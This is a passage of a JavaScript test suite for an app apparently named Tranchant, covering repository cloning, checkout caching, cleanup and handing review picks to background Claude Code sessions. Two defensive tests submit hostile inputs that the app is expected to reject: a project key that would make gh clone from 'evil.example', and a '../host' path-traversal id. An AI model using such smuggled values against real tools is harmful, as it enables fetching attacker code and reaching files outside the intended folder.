  assert.deepEqual(offered, { version, updating: false, latest: '999.0.0' })
  // npm said it installed, yet this command's folder still holds the old one: said, not passed over.
  const elsewhere = await run(process.execPath, [other.command, 'update'], { env })
  assert.equal(elsewhere.code, 1)
  assert.match(elsewhere.stderr, /npm installed tranchant 999\.0\.0 elsewhere/)
})

/** The cache's clone of `key`, under the test's state folder. @param {string} key */
const cloneDir = (key) => path.join(stateDir, 'clones', ...key.split('/'))

/**
 * Asks where `key`'s clone is until it is no longer being made.
 * @param {{ fetch: (route: string) => Promise<Response> }} app
 * @param {string} key
 */
async function cloneEnded(app, key) {
  for (let tries = 0; tries < 100; tries += 1) {
    const { clone } = await json(
      await app.fetch(`/api/home/clone?project=${encodeURIComponent(key)}`),
    )
    if (clone?.state !== 'cloning') return clone
    await sleep(50)
  }
  throw new Error('the clone never ended')
}

test('in the app, a folder is checked before it is kept as a project’s checkout; a session gives none', async (t) => {
  await rm(projectsFile(), { force: true })
  t.after(() => rm(projectsFile(), { force: true }))
  const plain = await tempDir(t, 'tranchant-plain-')
  const app = await startHome(t, plain, { standalone: true })
  const key = 'github.com/shop/web'
  const listed = await json(
    await app.fetch(`/api/home/requests?project=${encodeURIComponent(key)}`),
  )
  assert.equal(listed.noCheckout, `no checkout of ${key} on this machine yet`)
  assert.equal(listed.cache, cloneDir(key))
  const check = async (/** @type {object} */ body) =>
    json(
      await app.fetch('/api/home/checkout', {
        method: 'POST',
        body: JSON.stringify({ key, ...body }),
      }),
    )
  assert.deepEqual(await check({ folder: 'dev/web' }), {
    ok: false,
    said: 'dev/web is not a full path: start it with / or ~/',
  })
  assert.deepEqual(await check({ folder: path.join(plain, 'nope') }), {
    ok: false,
    said: `${path.join(plain, 'nope')} is not there`,
  })
  const loose = await tempDir(t, 'tranchant-loose-')
  assert.match(
    (await check({ folder: loose })).said,
    /is not a git checkout: it has no \.git/,
  )
  const other = await repository(t, 'https://github.com/shop/api.git')
  assert.deepEqual(await check({ folder: other, keep: true }), {
    ok: false,
    said: `${other} is a clone of github.com/shop/api, not of ${key}. Pick the project’s own clone, or clone it into the cache.`,
  })
  const own = await repository(t, 'git@github.com:Shop/Web.git')
  await mkdir(path.join(own, 'src'))
  // A folder inside it is its checkout's: the top is kept.
  assert.deepEqual(await check({ folder: path.join(own, 'src') }), { ok: true, dir: own })
  assert.deepEqual(JSON.parse(await readFile(projectsFile(), 'utf8')).checkouts, {})
  assert.deepEqual(await check({ folder: own, keep: true }), {
    ok: true,
    dir: own,
    kept: true,
  })
  assert.deepEqual(JSON.parse(await readFile(projectsFile(), 'utf8')).checkouts, {
    [key]: own,
  })
  const now = await json(
    await app.fetch(`/api/home/requests?project=${encodeURIComponent(key)}`),
  )
  assert.equal(now.checkout, own)
  assert.equal(now.cache, undefined)
  assert.equal(
    (
      await app.fetch('/api/home/checkout', {
        method: 'POST',
        body: JSON.stringify({ key: 'x', folder: own }),
      })
    ).status,
    400,
  )
  // Forgotten, its folder left as it is: the project asks again.
  const forgotten = await json(
    await app.fetch('/api/home/checkouts/forget', {
      method: 'POST',
      body: JSON.stringify({ key }),
    }),
  )
  assert.deepEqual(forgotten.checkouts, [])
  assert.equal(existsSync(own), true)

  const session = await startHome(t, plain)
  const refused = await session.fetch('/api/home/checkout', {
    method: 'POST',
    body: JSON.stringify({ key, folder: own }),
  })
  assert.equal(refused.status, 409)
  // A session may run in a clone: it neither removes nor forgets one.
  for (const route of ['/api/home/cache/clean', '/api/home/checkouts/forget'])
    assert.equal(
      (await session.fetch(route, { method: 'POST', body: JSON.stringify({ key }) }))
        .status,
      409,
    )
  const listedThere = await json(
    await session.fetch(`/api/home/requests?project=${encodeURIComponent(key)}`),
  )
  assert.equal(listedThere.cache, undefined)
  assert.equal(
    (
      await session.fetch('/api/home/clone', {
        method: 'POST',
        body: JSON.stringify({ key }),
      })
    ).status,
    409,
  )
})

test('in the app, a project is cloned partially into the cache with its CLI, kept as its checkout, and its picks run there', async (t) => {
  await rm(projectsFile(), { force: true })
  t.after(() => rm(projectsFile(), { force: true }))
  t.after(() => rm(path.join(stateDir, 'clones'), { recursive: true, force: true }))
  t.after(() => rm(path.join(fakeDir, 'terminal.txt'), { force: true }))
  const app = await startHome(t, await tempDir(t, 'tranchant-plain-'), {
    standalone: true,
  })
  const key = 'github.com/shop/web'
  await json(await app.fetch(`/api/home/requests?project=${encodeURIComponent(key)}`))
  const started = await app.fetch('/api/home/clone', {
    method: 'POST',
    body: JSON.stringify({ key }),
  })
  assert.equal(started.status, 202)
  const dir = cloneDir(key)
  assert.deepEqual((await json(started)).clone, {
    state: 'cloning',
    command: `gh repo clone shop/web ${dir} -- --filter=blob:none`,
  })
  assert.deepEqual(await cloneEnded(app, key), { state: 'done', dir })
  assert.ok(
    (await calls()).some(
      (line) =>
        line.startsWith('gh repo clone shop/web ') &&
        line.endsWith(' -- --filter=blob:none --progress'),
    ),
  )
  assert.deepEqual(JSON.parse(await readFile(projectsFile(), 'utf8')).checkouts, {
    [key]: dir,
  })
  const listed = await json(
    await app.fetch(`/api/home/requests?project=${encodeURIComponent(key)}`),
  )
  assert.equal(listed.checkout, dir)
  assert.equal(listed.cached, true)
  const used = path.join(dir, '.git', 'tranchant-used')
  await utimes(used, new Date('2026-01-01'), new Date('2026-01-01'))
  const picked = await app.fetch('/api/home/pick', {
    method: 'POST',
    body: JSON.stringify({ url: PR.url, action: 'review' }),
  })
  assert.equal(picked.status, 202)
  assert.deepEqual(
    JSON.parse(await readFile(path.join(fakeDir, 'terminal.txt'), 'utf8')),
    [dir, pickLine(dir, `/tranchant review ${PR.url}`)],
  )
  // The pick notes the clone's use: the cleanup keeps it.
  assert.ok((await stat(used)).mtimeMs > Date.parse('2026-02-01'))
  const listing = await json(await app.fetch('/api/home/checkouts'))
  assert.deepEqual(listing.checkouts, [{ key, dir, cached: true }])
  assert.equal(listing.cache.length, 1)
  assert.equal(listing.cache[0].key, key)
  assert.equal(listing.cache[0].stale, false)
  assert.ok(listing.cache[0].bytes > 0)
  // Asked again, a clone already in the cache is kept as is.
  const again = await json(
    await app.fetch('/api/home/clone', { method: 'POST', body: JSON.stringify({ key }) }),
  )
  assert.deepEqual(again.clone, { state: 'done', dir })
  // Removed from the cache, it is forgotten as the checkout too.
  const removed = await json(
    await app.fetch('/api/home/cache/clean', {
      method: 'POST',
      body: JSON.stringify({ key }),
    }),
  )
  assert.deepEqual(
    removed.removed.map((/** @type {any} */ one) => one.key),
    [key],
  )
  assert.equal(existsSync(dir), false)
  assert.deepEqual(JSON.parse(await readFile(projectsFile(), 'utf8')).checkouts, {})
})

test('a clone refused for an SSH key says how to clone over HTTPS; one canceled leaves nothing in the cache', async (t) => {
  t.after(() => rm(path.join(stateDir, 'clones'), { recursive: true, force: true }))
  const app = await startHome(t, await tempDir(t, 'tranchant-plain-'), {
    standalone: true,
  })
  const key = 'gitlab.com/team/infra'
  await writeFile(path.join(fakeDir, 'clone-fails'), '')
  t.after(() => rm(path.join(fakeDir, 'clone-fails'), { force: true }))
  await app.fetch('/api/home/clone', { method: 'POST', body: JSON.stringify({ key }) })
  const failed = await cloneEnded(app, key)
  assert.equal(failed.state, 'failed')
  assert.equal(
    failed.said,
    'git@github.com: Permission denied (publickey). fatal: Could not read from remote repository.',
  )
  assert.deepEqual(failed.hint, {
    said: 'glab lists the project with its own login, but git clones over SSH, with your SSH key. Add the key to gitlab.com, or have glab clone over HTTPS:',
    command: 'glab config set git_protocol https --host gitlab.com',
  })
  assert.deepEqual(await readdir(path.dirname(cloneDir(key))), [])

  await rm(path.join(fakeDir, 'clone-fails'))
  await writeFile(path.join(fakeDir, 'clone-slow'), '')
  t.after(() => rm(path.join(fakeDir, 'clone-slow'), { force: true }))
  await app.fetch('/api/home/clone', { method: 'POST', body: JSON.stringify({ key }) })
  // Its progress, as git says it.
  for (let tries = 0; tries < 100; tries += 1) {
    const { clone } = await json(
      await app.fetch(`/api/home/clone?project=${encodeURIComponent(key)}`),
    )
    if (clone.percent === 60) break
    await sleep(50)
  }
  const { clone: going } = await json(
    await app.fetch(`/api/home/clone?project=${encodeURIComponent(key)}`),
  )
  assert.deepEqual(
    { state: going.state, phase: going.phase, percent: going.percent },
    { state: 'cloning', phase: 'Receiving objects', percent: 60 },
  )
  const canceled = await json(
    await app.fetch('/api/home/clone/cancel', {
      method: 'POST',
      body: JSON.stringify({ key }),
    }),
  )
  assert.deepEqual(canceled, { canceled: true })
  assert.deepEqual(await cloneEnded(app, key), { state: 'canceled' })
  assert.deepEqual(await readdir(path.dirname(cloneDir(key))), [])
})

test('a clone no review used for 30 days goes when the app opens; Clean now removes those past the rule', async (t) => {
  await rm(projectsFile(), { force: true })
  t.after(() => rm(projectsFile(), { force: true }))
  t.after(() => rm(path.join(stateDir, 'clones'), { recursive: true, force: true }))
  const old = new Date(Date.now() - 31 * 24 * 60 * 60_000)
  /** A clone in the cache, last used at `at`. @param {string} key @param {Date} at */
  const cached = async (key, at) => {
    const dir = cloneDir(key)
    await mkdir(path.dirname(dir), { recursive: true })
    const ran = await run('git', ['init', '-q', '-b', 'main', dir])
    assert.equal(ran.code, 0, ran.stderr)
    await writeFile(path.join(dir, '.git', 'tranchant-used'), '')
    await utimes(path.join(dir, '.git', 'tranchant-used'), at, at)
    await utimes(path.join(dir, '.git', 'config'), at, at)
    return dir
  }
  const stale = await cached('github.com/shop/old', old)
  const fresh = await cached('github.com/shop/new', new Date())
  // One reviewed lately is in use, however old its mark.
  const reviewed = await cached('github.com/shop/reviewed', old)
  await writeReview(reviewDir(reviewed, 'rev-1'), { id: 'rev-1' })
  // Half made by an app that ended: removed once a day old.
  const half = `${cloneDir('github.com/shop/half')}.part-1234abcd`
  await mkdir(half, { recursive: true })
  await utimes(half, old, old)
  // Another app's clone being made: left alone.
  const making = `${cloneDir('github.com/shop/making')}.part-abcd1234`
  await mkdir(making, { recursive: true })
  // A project whose name holds `.part-` is a clone like any other.
  const named = await cached('github.com/shop/build.part-2', new Date())
  // Holding work: never removed, however old.
  const worked = await cached('github.com/shop/worked', old)
  await writeFile(path.join(worked, 'fix.txt'), 'a fix\n')
  const app = await startHome(t, await tempDir(t, 'tranchant-plain-'), {
    standalone: true,
  })
  for (let tries = 0; tries < 100 && existsSync(stale); tries += 1) await sleep(50)
  assert.equal(existsSync(stale), false)
  assert.equal(existsSync(half), false)
  assert.equal(existsSync(fresh), true)
  assert.equal(existsSync(reviewed), true)
  assert.equal(existsSync(making), true)
  assert.equal(existsSync(named), true)
  assert.equal(existsSync(worked), true)
  const listing = await json(await app.fetch('/api/home/checkouts'))
  assert.deepEqual(
    listing.cache
      .map((/** @type {any} */ one) => [one.key, one.stale])
      .toSorted((/** @type {any} */ a, /** @type {any} */ b) => a[0].localeCompare(b[0])),
    [
      ['github.com/shop/build.part-2', false],
      ['github.com/shop/new', false],
      ['github.com/shop/reviewed', false],
      ['github.com/shop/worked', true],
    ],
  )
  assert.equal(listing.unusedDays, 30)
  // Past the rule since: Clean now removes it, and only it.
  const at = path.join(fresh, '.git', 'tranchant-used')
  await utimes(at, old, old)
  await utimes(path.join(fresh, '.git', 'config'), old, old)
  const cleaned = await json(
    await app.fetch('/api/home/cache/clean', { method: 'POST', body: '{}' }),
  )
  assert.deepEqual(
    cleaned.removed.map((/** @type {any} */ one) => one.key),
    ['github.com/shop/new'],
  )
  assert.deepEqual(cleaned.failed, [
    { key: 'github.com/shop/worked', said: 'it has changes not committed: kept' },
  ])
  assert.equal(existsSync(reviewed), true)
  assert.equal(existsSync(worked), true)
})

test('a clone removed from the cache leaves a folder chosen since as the checkout; a key gh would misread is refused', async (t) => {
  await rm(projectsFile(), { force: true })
  t.after(() => rm(projectsFile(), { force: true }))
  t.after(() => rm(path.join(stateDir, 'clones'), { recursive: true, force: true }))
  const app = await startHome(t, await tempDir(t, 'tranchant-plain-'), {
    standalone: true,
  })
  const key = 'github.com/shop/web'
  await app.fetch('/api/home/clone', { method: 'POST', body: JSON.stringify({ key }) })
  assert.equal((await cloneEnded(app, key)).state, 'done')
  const own = await repository(t, 'https://github.com/shop/web.git')
  await app.fetch('/api/home/checkout', {
    method: 'POST',
    body: JSON.stringify({ key, folder: own, keep: true }),
  })
  const cleaned = await json(
    await app.fetch('/api/home/cache/clean', {
      method: 'POST',
      body: JSON.stringify({ key }),
    }),
  )
  assert.deepEqual(
    cleaned.removed.map((/** @type {any} */ one) => one.key),
    [key],
  )
  assert.deepEqual(JSON.parse(await readFile(projectsFile(), 'utf8')).checkouts, {
    [key]: own,
  })
  // gh reads a third part as a host: this would clone from evil.example.
  const odd = await app.fetch('/api/home/clone', {
    method: 'POST',
    body: JSON.stringify({ key: 'github.com/evil.example/o/r' }),
  })
  assert.equal(odd.status, 400)
})

test('a clone with a CLI that is not installed says so, not that the clone stopped', async (t) => {
  const state = await tempDir(t)
  const script = [
    `const { startClone, cloneOf } = await import(${JSON.stringify(path.join(SCRIPTS, 'lib', 'checkouts.mjs'))})`,
    "const key = 'github.com/shop/web'",
    "await startClone(key, { tool: 'gh', host: 'github.com', path: 'shop/web' }, async () => {}, 'auto')",
    "while (cloneOf(key)?.state === 'cloning') await new Promise((done) => setTimeout(done, 20))",
    'await new Promise((done) => setTimeout(done, 100))',
    'console.log(JSON.stringify(cloneOf(key)))',
  ].join('\n')
  const ran = await run(process.execPath, ['--input-type=module', '-e', script], {
    env: {
      TRANCHANT_STATE_DIR: state,
      TRANCHANT_GH: path.join(state, 'no-such-gh'),
    },
  })
  assert.equal(ran.code, 0, ran.stderr)
  const clone = JSON.parse(ran.stdout)
  assert.equal(clone.state, 'failed')
  assert.equal(clone.said, 'gh is not installed, or not on the PATH')
  assert.deepEqual(await readdir(path.join(state, 'clones', 'github.com', 'shop')), [])
})

/** The checkout's host folder under the test's state folder (lib/hosts.mjs's hostDir reads the machine's). */
const hostFolder = (/** @type {string} */ checkout) =>
  path.join(stateDir, 'hosts', hashOf(checkout))

/** A folder of its own for the fake claude, `files` in it. @param {any} t @param {string[]} files */
async function claudeDir(t, files) {
  const dir = await tempDir(t, 'tranchant-claude-')
  for (const name of files) await writeFile(path.join(dir, name), '')
  return dir
}

/** What the fake claude was asked, in order. @param {string} dir */
const claudeCalls = async (dir) =>
  (await readFile(path.join(dir, 'claude.txt'), 'utf8').catch(() => ''))
    .split('\n')
    .filter(Boolean)
    .map((line) => JSON.parse(line))

/**
 * Starts a script of the host's side with the tests' environment, until its
 * first line on stdout or `ms`, then ends it.
 * @param {string} script
 * @param {string[]} args
 * @returns {Promise<string>}
 */
function firstLineOf(script, args, ms = 5000) {
  const child = spawn(process.execPath, [path.join(SCRIPTS, script), ...args], {
    env: { ...process.env, ...testEnv(), TRANCHANT_LINK_POLL_MS: '20' },
    stdio: ['ignore', 'pipe', 'inherit'],
  })
  return new Promise((resolve) => {
    let output = ''
    const done = () => {
      clearTimeout(timer)
      child.kill()
      resolve(output.split('\n')[0] ?? '')
    }
    const timer = setTimeout(done, ms)
    child.stdout.on('data', (chunk) => {
      output += chunk
      if (output.includes('\n')) done()
    })
    child.on('exit', done)
  })
}

/** @param {string} script @param {string[]} args */
const hostSide = (script, args) =>
  run(process.execPath, [path.join(SCRIPTS, script), ...args], { env: testEnv() })

test('standalone, a pick goes to the checkout’s host, started once in the background, as a file in its inbox; the request is held until the host answers', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const bg = await claudeDir(t, ['bg'])
  const home = await startHome(t, project, {
    standalone: true,
    env: { FAKE_CLAUDE_DIR: bg },
  })
  await json(await home.fetch('/api/home/requests'))
  const pick = (/** @type {object} */ body) =>
    home.fetch('/api/home/pick', { method: 'POST', body: JSON.stringify(body) })
  const started = await pick({ url: PR.url, action: 'review' })
  assert.equal(started.status, 202)
  const answer = await json(started)
  assert.deepEqual(
    { ...answer, pick: typeof answer.pick },
    {
      started: 'review',
      via: 'host',
      pick: 'string',
      command: `/tranchant review ${PR.url}`,
    },
  )
  const [first, ...rest] = await claudeCalls(bg)
  // In the checkout, named, on the marker and its token: no prompt the model reads.
  assert.equal(first.cwd, project)
  // On the app's own plugin, whatever Claude Code installed.
  assert.deepEqual(first.args.slice(0, 5), [
    '--bg',
    '--plugin-dir',
    PLUGIN_ROOT,
    '-n',
    'Tranchant host',
  ])
  const token = /^tranchant-host ([0-9a-f]{32})$/.exec(first.args[5])?.[1]
  assert.ok(token, first.args[5])
  const dir = hostFolder(project)
  const record = JSON.parse(await readFile(path.join(dir, 'host.json'), 'utf8'))
  assert.deepEqual(
    {
      checkout: record.checkout,
      token: record.token,
      id: record.id,
      starting: record.starting,
      plugin: record.plugin,
    },
    {
      checkout: project,
      token,
      id: 'abcd1234',
      starting: undefined,
      plugin: { version: record.plugin.version, root: PLUGIN_ROOT },
    },
  )
  assert.equal((await stat(path.join(dir, 'host.json'))).mode & 0o777, 0o600)
  assert.equal(rest.length, 0)
  const inbox = JSON.parse(
    await readFile(path.join(dir, 'inbox', `${answer.pick}.json`), 'utf8'),
  )
  assert.deepEqual(
    { line: inbox.line, url: inbox.url, token: inbox.token },
    { line: `REVIEW ${PR.url}`, url: PR.url, token },
  )

  // Held until answered, never after a fixed time; another request goes to the same host.
  const again = await pick({ url: PR.url, action: 'review' })
  assert.equal(again.status, 409)
  assert.equal((await json(again)).error, 'already starting: it opens here')
  const comments = await json(await pick({ url: MINE.url, action: 'comments' }))
  assert.equal(comments.via, 'host')
  assert.deepEqual(
    (await claudeCalls(bg)).slice(1).map((one) => one.args),
    [
      ['agents', '--json'],
      ['agents', '--json'],
    ],
  )
  const state = (/** @type {string} */ id, url = PR.url) =>
    home.fetch(`/api/home/pick?url=${encodeURIComponent(url)}&id=${id}`).then(json)
  assert.deepEqual(await state(answer.pick), { waiting: true })

  // The session records itself as the host, reads its inbox, and answers.
  const session = 'abcd1234-0000-4000-8000-000000000000'
  const recorded = await hostSide('host.mjs', [
    'record',
    '--token',
    token,
    '--session',
    session,
    '--auth',
    'bearer',
  ])
  assert.equal(recorded.stdout.trim(), `HOSTING ${project}`)
  assert.equal(
    JSON.parse(await readFile(path.join(dir, 'state.json'), 'utf8')).state,
    'hosting',
  )
  assert.equal(
    (await hostSide('host.mjs', ['again', '--session', session])).stdout.trim(),
    `HOSTING ${project}`,
  )
  assert.equal(
    await firstLineOf('link.mjs', ['--checkout', project, '--session', session]),
    `PICK ${answer.pick} REVIEW ${PR.url}`,
  )
  assert.ok(existsSync(path.join(dir, 'reading', `${answer.pick}.json`)))
  const answered = await hostSide('link.mjs', [
    '--checkout',
    project,
    '--answer',
    answer.pick,
    '--served',
    '/s/reviews/r1',
    '--said',
    'Reviewing with 4 lenses.',
  ])
  assert.equal(answered.stdout.trim(), `ANSWERED ${answer.pick}`)
  assert.deepEqual(await state(answer.pick), {
    served: true,
    review: '/s/reviews/r1',
    said: 'Reviewing with 4 lenses.',
  })
  // Answered, its claim released: it can be picked again.
  assert.equal((await pick({ url: PR.url, action: 'review' })).status, 202)
  const unknown = await home.fetch(
    `/api/home/pick?url=${encodeURIComponent(PR.url)}&id=1-00000000`,
  )
  assert.equal(unknown.status, 404)
  const traversal = await home.fetch(
    `/api/home/pick?url=${encodeURIComponent(PR.url)}&id=${encodeURIComponent('../host')}`,
  )
  assert.equal(traversal.status, 404)
})

test('a session whose token no host.json holds stops itself; one that would bill the API is refused, and its picks say why', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const bg = await claudeDir(t, ['bg'])
  const home = await startHome(t, project, {
    standalone: true,
    env: { FAKE_CLAUDE_DIR: bg },
  })
  await json(await home.fetch('/api/home/requests'))
  const orphan = await hostSide('host.mjs', [
    'record',
    '--token',
    'f'.repeat(32),
    '--session',
    'eeee0000-0000',
    '--auth',
    'bearer',
  ])
  assert.match(orphan.stdout, /^ORPHAN no host\.json holds its token/)
  assert.match(
    await readFile(path.join(stateDir, 'hosts', 'hosts.log'), 'utf8'),
    /session eeee0000-0000 stopped itself: no host\.json holds its token/,
  )
  const answer = await json(
    await home.fetch('/api/home/pick', {
      method: 'POST',
      body: JSON.stringify({ url: PR.url, action: 'review' }),
    }),
  )
  const [{ args }] = await claudeCalls(bg)
  const token = args.at(-1).split(' ')[1]
  const refused = await hostSide('host.mjs', [
    'record',
    '--token',
    token,
    '--session',
    'abcd1234-0000',
    '--auth',
    'api-key',
  ])
  assert.match(refused.stdout, /^REFUSED this session would bill the API/)
  const said = await json(
    await home.fetch(
      `/api/home/pick?url=${encodeURIComponent(PR.url)}&id=${answer.pick}`,
    ),
  )
  assert.equal(said.refused, true)
  assert.equal(
    said.said,
    'this session would bill the API: it is signed in with an Anthropic Console account, not with claude.ai',
  )
  // No host will read it: the pick and its claim are gone, and the next pick starts another host.
  assert.ok(!existsSync(path.join(hostFolder(project), 'inbox', `${answer.pick}.json`)))
  assert.equal(
    (
      await home.fetch('/api/home/pick', {
        method: 'POST',
        body: JSON.stringify({ url: PR.url, action: 'review' }),
      })
    ).status,
    202,
  )
  assert.equal((await claudeCalls(bg)).filter((one) => one.args[0] === '--bg').length, 2)
})

test('a pick left in reading by a session that is gone is answered lost', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const dir = hostFolder(project)
  await mkdir(path.join(dir, 'reading'), { recursive: true })
  const id = '1000-0a0b0c0d'
  await writeFile(
    path.join(dir, 'reading', `${id}.json`),
    JSON.stringify({ id, line: `REVIEW ${PR.url}`, url: PR.url, token: 'x', asked: 1 }),
  )
  await writeFile(path.join(dir, 'reading', `${id}.reader`), String(await deadPid()))
  // No host.json names this session: once the lost pick is answered, it retires.
  assert.equal(
    await firstLineOf('link.mjs', ['--checkout', project, '--session', 's1']),
    `RETIRED session s1 is no longer the host of ${project}`,
  )
  assert.deepEqual(
    JSON.parse(await readFile(path.join(dir, 'done', `${id}.answer.json`), 'utf8')),
    { refused: true, said: 'lost: pick it again' },
  )
  assert.ok(!existsSync(path.join(dir, 'reading', `${id}.json`)))
})

/** The pid of a process that ran and is gone. */
async function deadPid() {
  const child = spawn(process.execPath, ['-e', ''])
  await new Promise((done) => child.on('exit', done))
  return child.pid ?? 999_999
}

/** A host recorded by hand: host.json holding `token`, its state naming session `session` hosting. */
async function hostedBy(
  /** @type {string} */ project,
  token = 'a'.repeat(32),
  session = 's1',
) {
  const dir = hostFolder(project)
  await mkdir(dir, { recursive: true })
  await writeFile(
    path.join(dir, 'host.json'),
    JSON.stringify({
      checkout: project,
      token,
      asked: Date.now(),
      app: 1,
      id: 'abcd1234',
    }),
  )
  await writeFile(
    path.join(dir, 'state.json'),
    JSON.stringify({ token, session, state: 'hosting', at: Date.now() }),
  )
  return { dir, token, session }
}

test('a pick no host takes is answered refused once it waited too long, its claim released', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const bg = await claudeDir(t, ['bg'])
  const home = await startHome(t, project, {
    standalone: true,
    env: { FAKE_CLAUDE_DIR: bg },
  })
  await json(await home.fetch('/api/home/requests'))
  const pick = () =>
    home.fetch('/api/home/pick', {
      method: 'POST',
      body: JSON.stringify({ url: PR.url, action: 'review' }),
    })
  const answer = await json(await pick())
  const file = path.join(hostFolder(project), 'inbox', `${answer.pick}.json`)
  const waiting = JSON.parse(await readFile(file, 'utf8'))
  await writeFile(file, JSON.stringify({ ...waiting, asked: Date.now() - 120_000 }))
  // The 90 seconds run from the later of the pick and the host's start.
  const hostFile = path.join(hostFolder(project), 'host.json')
  const record = JSON.parse(await readFile(hostFile, 'utf8'))
  await writeFile(hostFile, JSON.stringify({ ...record, asked: Date.now() - 120_000 }))
  const said = await json(
    await home.fetch(
      `/api/home/pick?url=${encodeURIComponent(PR.url)}&id=${answer.pick}`,
    ),
  )
  assert.equal(said.refused, true)
  assert.match(
    said.said,
    /^the background session did not load Tranchant, and never became this project's host: update Claude Code, then pick it again \(see .*hosts\.log\)$/,
  )
  assert.ok(!existsSync(file))
  assert.equal((await pick()).status, 202)
})

test('a host that never recorded itself is replaced, and stopped; its picks say so', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const bg = await claudeDir(t, ['bg'])
  const home = await startHome(t, project, {
    standalone: true,
    env: { FAKE_CLAUDE_DIR: bg },
  })
  await json(await home.fetch('/api/home/requests'))
  const pick = (/** @type {string} */ url, /** @type {string} */ action) =>
    home
      .fetch('/api/home/pick', { method: 'POST', body: JSON.stringify({ url, action }) })
      .then(json)
  const first = await pick(PR.url, 'review')
  const file = path.join(hostFolder(project), 'host.json')
  const record = JSON.parse(await readFile(file, 'utf8'))
  await writeFile(file, JSON.stringify({ ...record, asked: Date.now() - 120_000 }))
  const second = await pick(MINE.url, 'comments')
  assert.equal(second.via, 'host')
  assert.deepEqual(
    (await claudeCalls(bg)).map((one) => one.args.slice(0, 2)),
    [
      ['--bg', '--plugin-dir'],
      ['stop', 'abcd1234'],
      ['--bg', '--plugin-dir'],
    ],
  )
  assert.notEqual(JSON.parse(await readFile(file, 'utf8')).token, record.token)
  assert.deepEqual(
    await json(
      await home.fetch(
        `/api/home/pick?url=${encodeURIComponent(PR.url)}&id=${first.pick}`,
      ),
    ),
    {
      refused: true,
      said: 'the background session it went to did not start, or was replaced: pick it again',
    },
  )
})

test('a host of another Tranchant takes no pick: replaced once free, stopped when its app is gone; one that loaded another plugin than asked is refused', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const bg = await claudeDir(t, ['bg'])
  const home = await startHome(t, project, {
    standalone: true,
    env: { FAKE_CLAUDE_DIR: bg },
  })
  await json(await home.fetch('/api/home/requests'))
  const pick = (/** @type {string} */ url, /** @type {string} */ action) =>
    home.fetch('/api/home/pick', {
      method: 'POST',
      body: JSON.stringify({ url, action }),
    })
  const dir = hostFolder(project)
  const hostFile = path.join(dir, 'host.json')
  const stateFile = path.join(dir, 'state.json')
  let sessions = 0
  /** The host the last `--bg` started records itself, and answers the pick it was started for. @param {string} id */
  const hosting = async (id) => {
    sessions += 1
    const session = `abcd1234-${3000 + sessions}-4000-8000-000000000000`
    const token = (await jsonIn(hostFile)).token
    const recorded = await hostSide('host.mjs', [
      'record',
      '--token',
      token,
      '--session',
      session,
      '--auth',
      'bearer',
    ])
    assert.equal(recorded.stdout.trim(), `HOSTING ${project}`)
    await hostSide('link.mjs', ['--checkout', project, '--answer', id, '--refused', 'no'])
    return session
  }
  const stops = async () =>
    (await claudeCalls(bg)).filter((one) => one.args[0] === 'stop').length
  const starts = async () =>
    (await claudeCalls(bg)).filter((one) => one.args[0] === '--bg').length

  const first = await json(await pick(PR.url, 'review'))
  const session = await hosting(first.pick)
  const state = await jsonIn(stateFile)
  assert.deepEqual(
    { format: state.format, version: state.version, root: state.root },
    { format: 1, version: PLUGIN_VERSION, root: PLUGIN_ROOT },
  )

  // Started by an app of another version, since updated, and at work: no pick crosses, none is lost.
  const record = await jsonIn(hostFile)
  const older = { ...record, plugin: { version: '0.0.1', root: '/old' } }
  await writeFile(hostFile, JSON.stringify(older))
  await doing(session, 1)
  const held = await pick(MINE.url, 'comments')
  assert.equal(held.status, 409)
  assert.equal(
    (await json(held)).error,
    `The background session there runs Tranchant 0.0.1 (/old), not this app's ${PLUGIN_VERSION}, and 1 agent(s) of it run, 0 wait: it is replaced once they ended, pick again then.`,
  )
  // Its app still runs (this one, here): it keeps its host, said as another's.
  const [other] = await hostsOf(home, project)
  assert.deepEqual(
    { standing: other.standing, outdated: other.outdated },
    { standing: 'other', outdated: true },
  )
  assert.equal(await stops(), 0)

  // Free, it is replaced by the pick: stopped, and one started on this app's plugin.
  await doing(session, 0)
  const second = await pick(MINE.url, 'comments')
  assert.equal(second.status, 202)
  assert.deepEqual([await stops(), await starts()], [1, 2])
  assert.deepEqual((await jsonIn(hostFile)).plugin, {
    version: PLUGIN_VERSION,
    root: PLUGIN_ROOT,
  })

  // Left by an app that is gone, and free: stopped when the panel asks, with no pick.
  await hosting((await json(second)).pick)
  await writeFile(
    hostFile,
    JSON.stringify({
      ...(await jsonIn(hostFile)),
      ...(older.plugin && { plugin: older.plugin }),
      app: 2 ** 22 + 1,
    }),
  )
  assert.deepEqual(await hostsOf(home, project), [])
  assert.equal(await stops(), 2)
  await assert.rejects(readFile(hostFile), { code: 'ENOENT' })

  // Started for this app, its session says it runs another Tranchant: refused, with why.
  const third = await json(await pick(PR.url, 'review'))
  await hosting(third.pick)
  await writeFile(
    stateFile,
    JSON.stringify({
      ...(await jsonIn(stateFile)),
      version: '0.0.1',
      root: '/installed',
    }),
  )
  const foreign = await pick(MINE.url, 'comments')
  assert.equal(foreign.status, 409)
  assert.match(
    (await json(foreign)).error,
    /^The background session loaded Tranchant 0\.0\.1 \(\/installed\), not the app's .*: this Claude Code does not let --plugin-dir win over a plugin it installed\. Update Claude Code, or uninstall that plugin\.$/,
  )
  assert.equal(await starts(), 3)

  // The same, said by the session itself as it records: it never reads the inbox.
  await writeFile(
    hostFile,
    JSON.stringify({
      ...(await jsonIn(hostFile)),
      plugin: { version: '9.9.9', root: '/app' },
    }),
  )
  const refused = await hostSide('host.mjs', [
    'record',
    '--token',
    (await jsonIn(hostFile)).token,
    '--session',
    'abcd1234-3999-4000-8000-000000000000',
    '--auth',
    'bearer',
  ])
  assert.match(
    refused.stdout,
    /^REFUSED the background session loaded Tranchant .*, not the app's 9\.9\.9 \(\/app\)/,
  )
  assert.equal((await jsonIn(stateFile)).state, 'refused')

  // A state of a format this code does not know: a newer Tranchant's host, neither read nor replaced.
  const fourth = await pick(PR.url, 'review')
  assert.equal(fourth.status, 202)
  await hosting((await json(fourth)).pick)
  await writeFile(stateFile, JSON.stringify({ ...(await jsonIn(stateFile)), format: 99 }))
  const newer = await pick(MINE.url, 'comments')
  assert.equal(newer.status, 409)
  assert.match(
    (await json(newer)).error,
